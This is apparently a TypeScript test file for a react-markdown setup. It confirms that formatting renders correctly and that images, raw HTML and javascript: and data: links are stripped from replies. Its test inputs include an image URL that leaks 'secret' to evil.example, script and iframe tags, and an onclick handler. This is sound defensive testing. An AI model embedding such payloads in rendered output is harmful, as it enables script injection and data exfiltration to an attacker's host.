import { test } from "node:test";
import assert from "node:assert/strict";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import Markdown from "react-markdown";
import remarkGfm from "remark-gfm";
import { markdownOptions } from "../../src/lib/markdown-config.ts";

const render = (md: string) =>
  renderToStaticMarkup(createElement(Markdown, { ...markdownOptions, remarkPlugins: [remarkGfm] }, md));

test("formatting becomes real elements: bold, numbered lists, blockquotes, headings, tables", () => {
  const html = render(
    "## Biggest gaps\n\n1. **No owner** for exports\n\n> \"Open: who owns large exports?\"\n\n| a | b |\n|---|---|\n| 1 | 2 |",
  );
  assert.match(html, /<h2>Biggest gaps<\/h2>/);
  assert.match(html, /<strong>No owner<\/strong>/);
  assert.match(html, /<ol>/);
  assert.match(html, /<blockquote>/);
  assert.match(html, /<table>/);
  assert.doesNotMatch(html, /\*\*/);
});

test("images are removed, so a reply cannot make the browser fetch an attacker's URL", () => {
  const html = render("Look ![x](https://evil.example/leak?d=secret) and <img src=\"https://evil.example/p.png\">");
  assert.doesNotMatch(html, /<img/i);
  assert.doesNotMatch(html, /evil\.example\/leak/);
});

test("raw HTML in a reply is not rendered", () => {
  const html = render("<script>alert(1)</script><iframe src=\"https://evil.example\"></iframe><b onclick=\"x()\">hi</b>");
  assert.doesNotMatch(html, /<script|<iframe|onclick/i);
});

test("javascript: and data: links lose their destination", () => {
  const html = render("[a](javascript:alert(1)) [b](data:text/html,<p>x</p>) [c](https://ok.example/page)");
  assert.doesNotMatch(html, /javascript:/i);
  assert.doesNotMatch(html, /data:text/i);
  assert.match(html, /href="https:\/\/ok\.example\/page"/);
});

test("the configuration disallows images and skips HTML (checked directly, not only through rendering)", () => {
  assert.ok(markdownOptions.skipHtml);
  assert.ok(markdownOptions.disallowedElements?.includes("img"));
});
